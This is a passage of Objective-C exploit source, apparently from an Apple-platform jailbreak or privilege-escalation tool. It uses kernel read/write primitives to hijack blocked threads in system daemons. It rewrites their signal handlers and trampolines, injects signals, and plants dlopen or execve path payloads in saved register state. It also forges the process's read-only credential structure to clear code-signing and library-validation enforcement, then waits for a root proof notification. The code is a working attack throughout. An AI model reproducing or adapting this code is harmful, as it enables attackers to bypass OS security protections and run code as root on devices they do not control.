                    uint64_t trampAddress = entry->proc + kRSProcSigacts +
                        kRSSigactsTramp + (uint64_t)signal * 8ULL;
                    uint8_t originalPathRegion[88] = {0};
                    uint8_t originalExecArgvRegion[16] = {0};
                    uint8_t originalExecPtrRegion[16] = {0};
                    uint64_t pathStorage = execCall ?
                        (neonState + 16) :
                        (useGprPath ?
                            (saved + offsetof(RSSavedState64, x[6])) :
                            (useX18Path ?
                                (saved + offsetof(RSSavedState64, x[18])) :
                                (neonState + 16)));
                    uint64_t execArgvStorage = execCall ?
                        (neonState + 16 + kRSExecArgvNeonOffset) : 0;
                    if (!RSReadBytes(pathStorage,
                                     originalPathRegion,
                                     sizeof(originalPathRegion),
                                     @"selected thread path payload")) {
                        ++readFailures;
                        canSelect = NO;
                    } else if (execCall &&
                               (!RSReadBytes(execArgvStorage,
                                             originalExecArgvRegion,
                                             sizeof(originalExecArgvRegion),
                                             @"selected exec argv neon") ||
                                !RSReadBytes(saved + offsetof(RSSavedState64, x[19]),
                                             originalExecPtrRegion,
                                             sizeof(originalExecPtrRegion),
                                             @"selected exec arg regs"))) {
                        ++readFailures;
                        canSelect = NO;
                    } else {
                        int execArgvSlot = -9;
                        uint64_t execArgvPointer = 0;
                        if (execCall) {
                            execArgvSlot = -1;
                            execArgvPointer = frameSP +
                                kRSPayloadPathOffset +
                                kRSExecArgvNeonOffset;
                        }
                        RSTargetThread *target = &targets[chosen];
                        target->uthread = uthread;
                        target->thread = thread;
                        target->savedState = saved;
                        target->neonState = neonState;
                        target->state = state;
                        target->signal = signal;
                        target->bit = UINT32_C(1) << (signal - 1);
                        target->pathAddress = pathAddress;
                        target->pathStorage = pathStorage;
                        target->sigactAddress = actAddress;
                        target->trampAddress = trampAddress;
                        target->originalSigact = freeSigacts[freeIndex];
                        target->originalTramp = freeTramps[freeIndex];
                        target->originalSiglist = siglist;
                        target->originalThreadSigmask = sigmask;
                        target->clearThreadMask = selectedNeedsUnmask;
                        memcpy(target->originalPathRegion,
                               originalPathRegion,
                               sizeof(originalPathRegion));
                        memcpy(target->originalExecArgvRegion,
                               originalExecArgvRegion,
                               sizeof(originalExecArgvRegion));
                        memcpy(target->originalExecPtrRegion,
                               originalExecPtrRegion,
                               sizeof(originalExecPtrRegion));
                        target->execArgvSlot = execArgvSlot;
                        target->execArgvPointer = execArgvPointer;
                        target->execArgvStorage = execArgvStorage;
                        target->symbolName = symbol;
                        usedSignal[freeIndex] = YES;
                        ++chosen;
                    }
                }
                RSLog(logger,
                    @"THREAD index=%u uthread=0x%016llx thread=0x%016llx saved=0x%016llx neon=0x%016llx pc=0x%016llx lr=0x%016llx sp=0x%016llx frame=0x%016llx path=0x%016llx jophash=0x%016llx thread_state=0x%08x sigmask=0x%08x siglist=0x%08x symbol=%@ blocked=%d state_blocked=%d selected=%d signal=%d",
                    index, uthread, thread, saved, neonState, state.pc, state.lr,
                    state.sp, frameSP, pathAddress,
                    state.jophash, threadState, sigmask, siglist, symbol,
                    blocked, stateBlocked,
                    canSelect, canSelect ? targets[chosen - 1].signal : 0);
                if (observeOnly) {
                    RSLog(logger,
                        @"THREAD_STATE index=%u off=0x1e0 w0=0x%08x w1=0x%08x w2=0x%08x w3=0x%08x w4=0x%08x w5=0x%08x w6=0x%08x w7=0x%08x w8=0x%08x w9=0x%08x w10=0x%08x w11=0x%08x w12=0x%08x w13=0x%08x w14=0x%08x w15=0x%08x",
                        index, stateWords[0], stateWords[1], stateWords[2],
                        stateWords[3], stateWords[4], stateWords[5],
                        stateWords[6], stateWords[7], stateWords[8],
                        stateWords[9], stateWords[10], stateWords[11],
                        stateWords[12], stateWords[13], stateWords[14],
                        stateWords[15]);
                }
                if (observeOnly && !observeLight && index == 0) {
                    RSProbeTaskThreads(logger, entry->proc, uthread, index);
                }
            }
            uint64_t next = RSKernelPtr(nextRaw);
            if (!next || next == firstUthread) break;
            uthread = next;
        }
        RSLog(logger,
            @"THREAD_SCAN pid=%u name=%s scanned=%u chosen=%u read_failures=%u",
            entry->pid, entry->name, scanned, chosen, readFailures);
        if (chosen == 0) {
            RSLog(logger,
                @"FAIL reason=no_blocked_signal_thread pid=%u name=%s scanned=%u error=%@",
                entry->pid, entry->name, scanned,
                gRSError ?: @"no thread with blocked syscall PC");
            return NO;
        }
        for (unsigned i = 0; i < chosen; ++i) {
            RSTargetThread *t = &targets[i];
            RSLog(logger,
                @"ARMED_THREAD index=%u signal=%d uthread=0x%016llx thread=0x%016llx saved=0x%016llx neon=0x%016llx sp=0x%016llx path_addr=0x%016llx path_storage=0x%016llx path_mode=%s argv_slot=%d argv_ptr=0x%016llx old_siglist=0x%08x symbol=%@",
                i, t->signal, t->uthread, t->thread, t->savedState,
                t->neonState, t->state.sp, t->pathAddress,
                t->pathStorage,
                execCall ? "neon_exec" :
                    (useGprPath ? "gpr" : (useX18Path ? "x18" : "neon")),
                t->execArgvSlot, t->execArgvPointer,
                t->originalSiglist, t->symbolName);
        }
        if (observeOnly) {
            if (observeLight) {
                RSLog(logger,
                    @"OBSERVE_RESULT PASS pid=%u name=%s chosen=%u getuid=%u geteuid=%u light=1",
                    entry->pid, entry->name, chosen,
                    (unsigned)getuid(), (unsigned)geteuid());
                return YES;
            }
            uint64_t qBefore = 0, qAfter = 0, x18Before = 0, x18After = 0;
            uint64_t qAddr = targets[0].savedState +
                offsetof(RSSavedState64, x[28]);
            uint64_t x18Addr = targets[0].savedState +
                offsetof(RSSavedState64, x[18]);
            uint8_t regionBefore[88] = {0}, regionAfter[88] = {0};
            BOOL okBefore = RSRead64(qAddr, &qBefore, @"diag x28 before");
            BOOL okX18Before = RSRead64(x18Addr, &x18Before, @"diag x18 before");
            BOOL regionOk1 = RSReadBytes(x18Addr, regionBefore,
                sizeof(regionBefore), @"diag region before");
            usleep(500000);
            BOOL okAfter = RSRead64(qAddr, &qAfter, @"diag x28 after");
            BOOL okX18After = RSRead64(x18Addr, &x18After, @"diag x18 after");
            BOOL regionOk2 = RSReadBytes(x18Addr, regionAfter,
                sizeof(regionAfter), @"diag region after");
            NSMutableString *regionDiff = [NSMutableString string];
            for (unsigned wi = 0; wi < 11; ++wi) {
                uint64_t a = 0, b = 0;
                memcpy(&a, regionBefore + wi * 8, 8);
                memcpy(&b, regionAfter + wi * 8, 8);
                if (a != b) {
                    [regionDiff appendFormat:@" w%u:%016llx->%016llx", wi, a, b];
                }
            }
            RSLog(logger,
                @"DIAG_X28 addr=0x%016llx before=0x%016llx after=0x%016llx ok=%d/%d x18_addr=0x%016llx before=0x%016llx after=0x%016llx x18_ok=%d/%d region_ok=%d/%d region_diff=%@",
                qAddr, qBefore, qAfter, okBefore, okAfter,
                x18Addr, x18Before, x18After, okX18Before, okX18After,
                regionOk1, regionOk2, regionDiff.length ? regionDiff : @"none");
            RSLog(logger,
                @"OBSERVE_RESULT PASS pid=%u name=%s chosen=%u getuid=%u geteuid=%u",
                entry->pid, entry->name, chosen,
                (unsigned)getuid(), (unsigned)geteuid());
            return YES;
        }

        char wakeFileBuffer[PATH_MAX] = {0};
        snprintf(wakeFileBuffer, sizeof(wakeFileBuffer), "%s/tmp/rs_wake",
                 normalized.fileSystemRepresentation);
        const char *wakeFileCString = wakeFileBuffer;
        char docWakeFileBuffer[PATH_MAX] = {0};
        snprintf(docWakeFileBuffer, sizeof(docWakeFileBuffer),
                 "%s/Documents/rs_wake",
                 normalized.fileSystemRepresentation);
        const char *docWakeFileCString = docWakeFileBuffer;

        BOOL wrotePathRegion[kRSMaxInjectThreads] = {0};
        BOOL wroteExecArgv[kRSMaxInjectThreads] = {0};
        BOOL wroteExecPtr[kRSMaxInjectThreads] = {0};
        BOOL wroteSigact[kRSMaxInjectThreads] = {0};
        BOOL wroteTramp[kRSMaxInjectThreads] = {0};
        BOOL injected[kRSMaxInjectThreads] = {0};
        BOOL execReady[kRSMaxInjectThreads] = {0};
        unsigned execReadyCount = 0;
        BOOL wroteIgnore = NO, wroteMask = NO, wroteCatch = NO;
        BOOL forgedProcRo = NO;
        uint64_t originalProcRoRaw = 0;
        uint8_t originalSigactsSlots[0x68] = {0};
        BOOL targetInjectionAttempted = NO;
        BOOL success = NO;

        #define RS_FAIL_RESTORE(fmt, ...) do { \
            RSLog(logger, @"FAIL " fmt, ##__VA_ARGS__); \
            goto restore; \
        } while (0)

        for (unsigned i = 0; i < chosen; ++i) {
            RSTargetThread *t = &targets[i];
            if (!RSWrite64(t->sigactAddress, t->pathAddress,
                           @"thread ps_sigact")) {
                RS_FAIL_RESTORE("reason=sigact_write i=%u error=%@",
                                i, gRSError ?: @"unknown");
            }
            wroteSigact[i] = YES;
            if (!RSWrite64(t->trampAddress, targetTrampoline,
                           @"thread ps_trampact")) {
                RS_FAIL_RESTORE("reason=tramp_write i=%u error=%@",
                                i, gRSError ?: @"unknown");
            }
            wroteTramp[i] = YES;
        }

        uint32_t allBits = 0;
        for (unsigned i = 0; i < chosen; ++i) allBits |= targets[i].bit;
        if (!RSWrite32(entry->proc + kRSProcSigignore,
                       originalIgnore & ~allBits,
                       @"target p_sigignore")) {
            RS_FAIL_RESTORE("reason=proc_ignore_write error=%@",
                            gRSError ?: @"unknown");
        }
        wroteIgnore = YES;
        if (!RSWrite32(entry->proc + kRSProcSigmask,
                       originalMask & ~allBits,
                       @"target p_sigmask")) {
            RS_FAIL_RESTORE("reason=proc_mask_write error=%@",
                            gRSError ?: @"unknown");
        }
        wroteMask = YES;
        if (!RSWrite32(entry->proc + kRSProcSigcatch,
                       originalCatch | allBits,
                       @"target p_sigcatch")) {
            RS_FAIL_RESTORE("reason=proc_catch_write error=%@",
                            gRSError ?: @"unknown");
        }
        wroteCatch = YES;

        for (unsigned i = 0; i < chosen; ++i) {
            RSTargetThread *t = &targets[i];
            if (!t->clearThreadMask) continue;
            uint32_t currentThreadMask = 0;
            if (!RSRead32(t->uthread + kRSUthreadSigmask,
                          &currentThreadMask, @"target uu_sigmask")) {
                RS_FAIL_RESTORE("reason=thread_mask_read i=%u error=%@",
                                i, gRSError ?: @"unknown");
            }
            uint32_t newThreadMask = currentThreadMask & ~t->bit;
            if (newThreadMask != currentThreadMask) {
                if (!RSWrite32(t->uthread + kRSUthreadSigmask,
                               newThreadMask, @"target uu_sigmask")) {
                    RS_FAIL_RESTORE("reason=thread_mask_write i=%u error=%@",
                                    i, gRSError ?: @"unknown");
                }
                RSLog(logger,
                    @"UNMASK_THREAD index=%u signal=%d uthread=0x%016llx old=0x%08x new=0x%08x",
                    i, t->signal, t->uthread, currentThreadMask,
                    newThreadMask);
            }
        }

        if (execCall) {
            /* Prepare every selected thread, main thread first: a sleeping
             * daemon may only wake one of its mach_msg/select threads when
             * a notification arrives, and any ready thread can exec us. */
            for (unsigned i = 0; i < chosen; ++i) {
                RSTargetThread *t = &targets[i];
                uint64_t pathPtr = t->pathAddress;
                uint64_t argvPtr = t->execArgvPointer;
                uint64_t ptrWords[2] = { argvPtr, pathPtr };
                BOOL ready = YES;

                /* Set the restore flags before each write: the low-level
                 * observed writer can partially modify a buffer before
                 * returning failure. */
                wrotePathRegion[i] = YES;
                if (!RSWriteBytes(t->pathStorage,
                                  pathPayload, pathWriteSize,
                                  @"exec thread path payload")) {
                    ready = NO;
                }
                if (ready && t->execArgvStorage) {
                    wroteExecArgv[i] = YES;
                    uint64_t argvWords[2] = { pathPtr, 0 };
                    if (!RSWriteBytes(t->execArgvStorage,
                                      argvWords, sizeof(argvWords),
                                      @"exec thread argv neon")) {
                        ready = NO;
                    }
                }
                if (ready) {
                    wroteExecPtr[i] = YES;
                    if (!RSWrite64Fast(t->savedState +
                                           offsetof(RSSavedState64, x[19]),
                                       ptrWords[0],
                                       @"exec thread x19 argv") ||
                        !RSWrite64Fast(t->savedState +
                                           offsetof(RSSavedState64, x[20]),
                                       ptrWords[1],
                                       @"exec thread x20 path")) {
                        ready = NO;
                    }
                }
                if (ready) {
                    uint8_t pathVerify[88] = {0};
                    uint64_t ptrVerify[2] = {0, 0};
                    uint64_t argvVerify[2] = {0, 0};
                    uint64_t argvWanted[2] = { pathPtr, 0 };
                    BOOL verifyOK =
                        RSReadBytes(t->pathStorage, pathVerify,
                                    pathWriteSize,
                                    @"verify exec path payload") &&
                        memcmp(pathVerify, pathPayload, pathWriteSize) == 0 &&
                        RSReadBytes(t->savedState +
                                        offsetof(RSSavedState64, x[19]),
                                    ptrVerify, sizeof(ptrVerify),
                                    @"verify exec arg regs") &&
                        memcmp(ptrVerify, ptrWords, sizeof(ptrWords)) == 0;
                    if (verifyOK && t->execArgvStorage) {
                        verifyOK = RSReadBytes(t->execArgvStorage,
                                          argvVerify, sizeof(argvVerify),
                                          @"verify exec argv neon") &&
                            memcmp(argvVerify, argvWanted,
                                   sizeof(argvWanted)) == 0;
                    }
                    if (verifyOK) {
                        execReady[i] = YES;
                        ++execReadyCount;
                        RSLog(logger,
                            @"EXEC_TARGET_READY index=%u signal=%d path_addr=0x%016llx argv_ptr=0x%016llx argv_slot=%d saved=0x%016llx symbol=%@",
                            i, t->signal, t->pathAddress, argvPtr,
                            t->execArgvSlot, t->savedState, t->symbolName);
                        continue;
                    }
                }
                RSLog(logger,
                    @"EXEC_TARGET_SKIP index=%u symbol=%@ error=%@",
                    i, t->symbolName, gRSError ?: @"verify mismatch");
                if (wrotePathRegion[i]) {
                    (void)RSWriteBytes(t->pathStorage,
                                       t->originalPathRegion,
                                       pathWriteSize,
                                       @"exec skip restore path");
                }
                if (wroteExecArgv[i] && t->execArgvSlot >= 0) {
                    (void)RSWriteBytes(t->savedState +
                                           offsetof(RSSavedState64,
                                                    x[t->execArgvSlot]),
                                       t->originalExecArgvRegion,
                                       sizeof(t->originalExecArgvRegion),
                                       @"exec skip restore argv slot");
                }
                if (wroteExecPtr[i]) {
                    (void)RSWriteBytes(t->savedState +
                                           offsetof(RSSavedState64, x[19]),
                                       t->originalExecPtrRegion,
                                       sizeof(t->originalExecPtrRegion),
                                       @"exec skip restore arg");
                }
            }
            if (execReadyCount == 0) {
                RS_FAIL_RESTORE("reason=no_exec_target_ready chosen=%u",
                                chosen);
            }
            RSLog(logger, @"EXEC_READY_COUNT count=%u chosen=%u",
                  execReadyCount, chosen);
        }

        int payloadCheckToken = -1;
        int rootCheckToken = -1;
        int nonrootCheckToken = -1;
        int captureCheckToken = -1;
        if (!execCall && !creatCall) {
        (void)notify_register_check(
            "com.0xjohnny.Terminus.payload", &payloadCheckToken);
        (void)notify_register_check(
            "com.0xjohnny.Terminus.rootproof", &rootCheckToken);
        (void)notify_register_check(
            "com.0xjohnny.Terminus.nonroot", &nonrootCheckToken);
        (void)notify_register_check(
            kRSSelfCaptureName, &captureCheckToken);
        int ignoredCheck = 0;
        if (payloadCheckToken >= 0) {
            (void)notify_check(payloadCheckToken, &ignoredCheck);
        }
        if (rootCheckToken >= 0) {
            (void)notify_check(rootCheckToken, &ignoredCheck);
        }
        if (nonrootCheckToken >= 0) {
            (void)notify_check(nonrootCheckToken, &ignoredCheck);
        }
        if (captureCheckToken >= 0) {
            (void)notify_check(captureCheckToken, &ignoredCheck);
        }
        static const char localNotifyTestName[] =
            "com.0xjohnny.Terminus.localrx";
        int localNotifyToken = -1;
        int localNotifyFlag = 0;
        (void)notify_register_check(localNotifyTestName, &localNotifyToken);
        if (localNotifyToken >= 0) {
            int drainFlag = 0;
            (void)notify_check(localNotifyToken, &drainFlag);
            uint32_t postStatus = notify_post(localNotifyTestName);
            for (unsigned attempt = 0; attempt < 50; ++attempt) {
                if (notify_check(localNotifyToken, &localNotifyFlag) == 0 &&
                    localNotifyFlag) {
                    break;
                }
                usleep(20000);
            }
            RSLog(logger,
                @"NOTIFY_LOCAL_SELFTEST token=%d post_status=%u flag=%d",
                localNotifyToken, postStatus, localNotifyFlag);
        }
        RSLog(logger,
            @"NOTIFY_CHECK payload_token=%d root_token=%d nonroot_token=%d capture_token=%d mode=notify_check",
            payloadCheckToken, rootCheckToken, nonrootCheckToken,
            captureCheckToken);
        } else {
            RSLog(logger,
                @"NOTIFY_SETUP_SKIPPED mode=%s reason=%s",
                execCall ? "execve" : (chdirCall ? "chdir" : "creat"),
                execCall ? "avoid_waking_target_before_inject" :
                    (chdirCall ? "chdir_wake_stimuli_only" :
                     "creat_file_poll_only"));
        }

        if (gRSForgeProcRo) {
            /* Library validation is enforced from proc_ro+0x24 (csflags).
             * proc_ro is SPTM-protected read-only memory, but proc->p_proc_ro
             * is a writable pointer in struct proc. Point it at an exact copy
             * of proc_ro placed in the all-zero first 13 qwords of
             * ps_catchmask (proc+0x390..0x3f7; injected signal is >=26, so its
             * catchmask entry lies at offset >=0x68, outside the body) with
             * CS_REQUIRE_LV/CS_ENFORCEMENT cleared.
             *
             * The native zero carrier leaves residual data on some targets,
             * so do not compose write64 (zero+max) here. The catchmask slots
             * are already zero, and krw_kmax64(old=0, value) stores any value
             * exactly in one carrier transaction without touching zero64. */
            uint64_t rawRo = 0, ro = 0;
            if (!RSRead64(entry->proc + kRSProcRo, &rawRo,
                          @"proc_ro raw") ||
                (ro = RSKernelPtr(rawRo)) == 0 || !RSIsKernelPtr(ro)) {
                RS_FAIL_RESTORE("reason=proc_ro_read error=%@",
                                gRSError ?: @"invalid proc_ro");
            }
            uint8_t procRoBytes[0x68] = {0};
            uint64_t forgedRo = entry->proc + kRSProcSigacts +
                kRSSigactionsCatchmask;
            if (!RSReadBytes(ro, procRoBytes, sizeof(procRoBytes),
                             @"proc_ro copy") ||
                !RSReadBytes(forgedRo, originalSigactsSlots,
                             sizeof(originalSigactsSlots),
                             @"original catchmask scratch")) {
                RS_FAIL_RESTORE("reason=proc_ro_bytes error=%@",
                                gRSError ?: @"unknown");
            }
            originalProcRoRaw = rawRo;
            for (unsigned wi = 0; wi < 13; ++wi) {
                uint64_t originalWord = 0;
                memcpy(&originalWord, originalSigactsSlots + wi * 8, 8);
                if (originalWord != 0) {
                    RS_FAIL_RESTORE("reason=proc_ro_scratch_not_zero index=%u value=0x%016llx",
                                    wi, originalWord);
                }
            }
            uint32_t oldFlags = 0, newFlags = 0;
            memcpy(&oldFlags, procRoBytes + 0x24, sizeof(oldFlags));
            newFlags = oldFlags & ~(0x2000U | 0x1000U | 0x10U);
            memcpy(procRoBytes + 0x24, &newFlags, sizeof(newFlags));
            for (unsigned wi = 0; wi < 13; ++wi) {
                uint64_t desired = 0;
                memcpy(&desired, procRoBytes + wi * 8, 8);
                if (desired == 0) continue;
                int maxStatus = krw_kmax64(forgedRo + wi * 8, desired);
                if (maxStatus != KRWStatusOK) {
                    RS_FAIL_RESTORE("reason=proc_ro_max_write index=%u value=0x%016llx status=%d error=%@",
                                    wi, desired, maxStatus,
                                    krw_last_error() ?: @"unknown");
                }
                uint64_t verifyWord = 0;
                if (!RSRead64(forgedRo + wi * 8, &verifyWord,
                              @"verify forged proc_ro word") ||
                    verifyWord != desired) {
                    RS_FAIL_RESTORE("reason=proc_ro_word_verify index=%u wanted=0x%016llx got=0x%016llx error=%@",
                                    wi, desired, verifyWord,
                                    gRSError ?: @"unknown");
                }
            }
            uint8_t verifyBody[0x68] = {0};
            if (!RSReadBytes(forgedRo, verifyBody, sizeof(verifyBody),
                             @"verify forged proc_ro body") ||
                memcmp(verifyBody, procRoBytes, sizeof(procRoBytes)) != 0) {
                RS_FAIL_RESTORE("reason=proc_ro_body_verify error=%@",
                                gRSError ?: @"mismatch");
            }
            if (!RSWrite64Robust(entry->proc + kRSProcRo, forgedRo,
                                 @"forged proc_ro pointer")) {
                RS_FAIL_RESTORE("reason=proc_ro_pointer error=%@",
                                gRSError ?: @"unknown");
            }
            forgedProcRo = YES;
            uint64_t verifyRaw = 0;
            RSRead64(entry->proc + kRSProcRo, &verifyRaw,
                     @"verify proc_ro pointer");
            RSLog(logger,
                @"PROCRO_FORGE proc=0x%016llx old_ro=0x%016llx forged_ro=0x%016llx verify_raw=0x%016llx old_flags=0x%08x new_flags=0x%08x",
                entry->proc, rawRo, forgedRo, verifyRaw,
                oldFlags, newFlags);
            if (verifyRaw != forgedRo) {
                RS_FAIL_RESTORE("reason=proc_ro_verify wanted=0x%016llx got=0x%016llx",
                                forgedRo, verifyRaw);
            }
        }

        for (unsigned i = 0; i < chosen; ++i) {
            if (execCall && !execReady[i]) continue;
            RSTargetThread *t = &targets[i];
            if (!RSTargetStillLive(entry->proc, t,
                                   @"inject target liveness")) {
                RSLog(logger,
                    @"INJECT_SKIP index=%u signal=%d reason=target_not_live",
                    i, t->signal);
                continue;
            }
            uint64_t sigFieldAddress = t->uthread + kRSUthreadSiglist;
            uint64_t sigWordAddress = sigFieldAddress & ~7ULL;
            uint32_t sigShift =
                (uint32_t)((sigFieldAddress & 7ULL) * 8ULL);
            uint64_t sigFieldMask = 0xffffffffULL << sigShift;
            uint64_t astAddress = t->thread + (kRSThreadAst & ~7ULL);
            uint32_t astShift = (kRSThreadAst & 7ULL) * 8;
            if (!execCall) {
                /* Write the payload immediately before injection so the
                 * target's saved NEON state is fresh even after slow proc
                 * signal-disposition writes and notification setup.  Fast
                 * sealed qword stores keep a long container path well inside
                 * one blocked-syscall interval. */
                if (!RSTargetThreadStillArmed(t,
                        @"pre-path target stable")) {
                    RSLog(logger,
                        @"INJECT_SKIP index=%u signal=%d reason=target_not_blocked_before_path error=%@",
                        i, t->signal, gRSError ?: @"unknown");
                    continue;
                }
                wrotePathRegion[i] = YES;
                if (!RSWriteBytesSealed(t->pathStorage,
                                        pathPayload, pathWriteSize,
                                        @"thread dlopen path payload")) {
                    wrotePathRegion[i] = NO;
                    RS_FAIL_RESTORE("reason=path_write i=%u error=%@",
                                    i, gRSError ?: @"unknown");
                }
                uint8_t verifyPath[88] = {0};
                if (!RSReadBytes(t->pathStorage, verifyPath, pathWriteSize,
                                 @"inject verify path payload") ||
                    memcmp(verifyPath, pathPayload, pathWriteSize) != 0) {
                    wrotePathRegion[i] = NO;
                    RSLog(logger,
                        @"INJECT_SKIP index=%u signal=%d reason=path_payload_changed error=%@",
                        i, t->signal, gRSError ?: @"unknown");
                    continue;
                }
                if (!RSTargetThreadStillArmed(t,
                        @"post-path target stable")) {
                    wrotePathRegion[i] = NO;
                    RSLog(logger,
                        @"INJECT_SKIP index=%u signal=%d reason=target_state_changed_after_path error=%@",
                        i, t->signal, gRSError ?: @"unknown");
                    continue;
                }
            }
            uint64_t oldSigWord = 0;
            if (!RSRead64(sigWordAddress, &oldSigWord,
                          @"inject uthread siglist word")) {
                RS_FAIL_RESTORE("reason=siglist_read i=%u error=%@",
                                i, gRSError ?: @"unknown");
            }
            uint32_t currentSiglist =
                (uint32_t)((oldSigWord & sigFieldMask) >> sigShift);
            uint64_t oldAstWord = 0;
            if (!RSRead64(astAddress, &oldAstWord,
                          @"inject thread ast word")) {
                RS_FAIL_RESTORE("reason=ast_read i=%u error=%@",
                                i, gRSError ?: @"unknown");
            }
            uint64_t newSigWord = (oldSigWord & ~sigFieldMask) |
                ((uint64_t)(currentSiglist | t->bit) << sigShift);
            uint64_t newAstWord = oldAstWord |
                (kRSAstBSDMask << astShift);
            /* Final liveness check immediately before the two
             * single-transaction writes.  This must walk the live uthread
             * list rather than assume the target is the list head. */
            if (!RSUthreadInProcList(entry->proc, t->uthread,
                                     @"inject final uthread liveness")) {
                RSLog(logger,
                    @"INJECT_SKIP index=%u signal=%d reason=uthread_list_changed",
                    i, t->signal);
                continue;
            }
            if (!execCall && !RSTargetThreadStillArmed(t,
                    @"pre-inject target stable")) {
                wrotePathRegion[i] = NO;
                RSLog(logger,
                    @"INJECT_SKIP index=%u signal=%d reason=target_state_changed_before_inject error=%@",
                    i, t->signal, gRSError ?: @"unknown");
                continue;
            }
            targetInjectionAttempted = YES;
            int sigStatus = krw_kmax64(sigWordAddress, newSigWord);
            if (sigStatus != KRWStatusOK) {
                RS_FAIL_RESTORE("reason=siglist_fast_write i=%u status=%d error=%@",
                                i, sigStatus,
                                krw_last_error() ?: @"unknown");
            }
            int astStatus = krw_kmax64(astAddress, newAstWord);
            if (astStatus != KRWStatusOK) {
                RS_FAIL_RESTORE("reason=ast_fast_write i=%u status=%d error=%@",
                                i, astStatus,
                                krw_last_error() ?: @"unknown");
            }
            injected[i] = YES;
            RSLog(logger,
                @"INJECT index=%u signal=%d uthread=0x%016llx thread=0x%016llx old_siglist=0x%08x new_siglist=0x%08x ast_addr=0x%016llx old_ast=0x%016llx new_ast=0x%016llx sig_word_addr=0x%016llx old_sig_word=0x%016llx new_sig_word=0x%016llx fast=1",
                i, t->signal, t->uthread, t->thread, currentSiglist,
                currentSiglist | t->bit, astAddress, oldAstWord,
                newAstWord, sigWordAddress, oldSigWord, newSigWord);
            if (execCall && strcmp(entry->name, "fseventsd") != 0) {
                uint32_t immediateStatus =
                    notify_post("com.apple.Terminus.wake");
                RSLog(logger,
                    @"INJECT_WAKE index=%u notify_status=%u",
                    i, immediateStatus);
            }
        }

        if (execCall) {
            /* Register check tokens after the target has been armed so this
             * cannot disturb the target before injection.  The exec'd root
             * Terminus constructor posts rootproof immediately, before it
             * writes its proof files. */
            (void)notify_register_check(
                "com.0xjohnny.Terminus.payload", &payloadCheckToken);
            (void)notify_register_check(
                "com.0xjohnny.Terminus.rootproof", &rootCheckToken);
            (void)notify_register_check(
                "com.0xjohnny.Terminus.nonroot", &nonrootCheckToken);
            int ignoredCheck = 0;
            if (payloadCheckToken >= 0) {
                (void)notify_check(payloadCheckToken, &ignoredCheck);
            }
            if (rootCheckToken >= 0) {
                (void)notify_check(rootCheckToken, &ignoredCheck);
            }
            if (nonrootCheckToken >= 0) {
                (void)notify_check(nonrootCheckToken, &ignoredCheck);
            }
            RSLog(logger,
                @"NOTIFY_CHECK payload_token=%d root_token=%d nonroot_token=%d capture_token=%d mode=notify_check_postinject",
                payloadCheckToken, rootCheckToken, nonrootCheckToken,
                captureCheckToken);
        }

        BOOL configdWakeCall = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-configd-wake"];
        if (configdWakeCall && execCall && !gRSConfigdWakeStarted) {
            gRSConfigdWakeStarted = 1;
            pthread_t wakeThread;
            pthread_attr_t attributes;
            pthread_attr_init(&attributes);
            pthread_attr_setdetachstate(&attributes,
                PTHREAD_CREATE_DETACHED);
            int createStatus = pthread_create(&wakeThread, &attributes,
                RSConfigdWakeThread, NULL);
            pthread_attr_destroy(&attributes);
            RSLog(logger,
                @"CONFIGD_WAKE_START status=%d", createStatus);
        }
        static const char *const wakeNames[] = {
            "com.apple.system.timezone",
            "com.apple.system.config.network_change",
            "com.apple.system.powerstate",
            "com.apple.system.clock_set",
            "com.apple.Terminus.wake",
        };
        const unsigned wakeNameCount =
            sizeof(wakeNames) / sizeof(wakeNames[0]);
        uint32_t firstNotifyStatus = notify_post(wakeNames[0]);
        RSLog(logger,
            @"WAKE pid=%u name=%s notify_status=%u window_s=25 threads=%u",
            entry->pid, entry->name, firstNotifyStatus, chosen);

        CFAbsoluteTime proofStart = CFAbsoluteTimeGetCurrent();
        unsigned wakeIndex = 1;
        CFAbsoluteTime nextWaitLog = proofStart + 5.0;
        BOOL captureLogged = NO;
        int lastProofStatErrno[8];
        for (int i = 0; i < 8; ++i) lastProofStatErrno[i] = INT_MIN;
        while (CFAbsoluteTimeGetCurrent() - proofStart < 25.0) {
            if (chdirCall) {
                CFAbsoluteTime elapsedNow =
                    CFAbsoluteTimeGetCurrent() - proofStart;
                BOOL anyInjected = NO;
                for (unsigned i = 0; i < chosen; ++i) {
                    if (injected[i]) { anyInjected = YES; break; }
                }
                if (elapsedNow >= 3.0) {
                    if (anyInjected) {
                        RSLog(logger,
                            @"CHDIR_DELIVERED pid=%u name=%s elapsed_s=%.1f injected=1 getuid=%u geteuid=%u target_cwd=%@",
                            entry->pid, entry->name, elapsedNow,
                            (unsigned)getuid(), (unsigned)geteuid(),
                            payloadPath);
                        success = YES;
                    } else {
                        RSLog(logger,
                            @"FAIL reason=chdir_not_injected pid=%u name=%s",
                            entry->pid, entry->name);
                    }
                    break;
                }
            }
            if (gRSSelfTest && !gRSSelfPipeWoken) {
                char byte = 'x';
                ssize_t amount = write(gRSSelfPipe[1], &byte, 1);
                if (amount == 1) {
                    gRSSelfPipeWoken = YES;
                    RSLog(logger, @"SELF_WAKE pipe_write=1");
                }
            }
            notify_post(wakeNames[wakeIndex++ % wakeNameCount]);
            if (wakeFileCString) {
                int wakeFD = open(wakeFileCString,
                    O_CREAT | O_WRONLY | O_TRUNC, 0600);
                if (wakeFD >= 0) {
                    (void)write(wakeFD, "w", 1);
                    (void)fsync(wakeFD);
                    close(wakeFD);
                }
                (void)unlink(wakeFileCString);
            }
            if (docWakeFileCString) {
                int wakeFD = open(docWakeFileCString,
                    O_CREAT | O_WRONLY | O_TRUNC, 0600);
                if (wakeFD >= 0) {
                    (void)write(wakeFD, "w", 1);
                    (void)fsync(wakeFD);
                    close(wakeFD);
                }
                (void)unlink(docWakeFileCString);
            }
            int payloadFlag = 0, rootFlag = 0, nonrootFlag = 0;
            int captureFlag = 0;
            if (payloadCheckToken >= 0) {
                (void)notify_check(payloadCheckToken, &payloadFlag);
            }
            if (rootCheckToken >= 0) {
                (void)notify_check(rootCheckToken, &rootFlag);
            }
            if (nonrootCheckToken >= 0) {
                (void)notify_check(nonrootCheckToken, &nonrootFlag);
            }
            if (captureCheckToken >= 0) {
                (void)notify_check(captureCheckToken, &captureFlag);
            }
            if (payloadFlag || rootFlag || nonrootFlag) {
                RSLog(logger,
                    @"PROOF_NOTIFY pid=%u name=%s payload=%d root=%d nonroot=%d getuid=%u geteuid=%u",
                    entry->pid, entry->name, payloadFlag != 0,
                    rootFlag != 0, nonrootFlag != 0,
                    (unsigned)getuid(), (unsigned)geteuid());
            }
            int captureSeen = __atomic_load_n(&gRSSelfCaptureSeen,
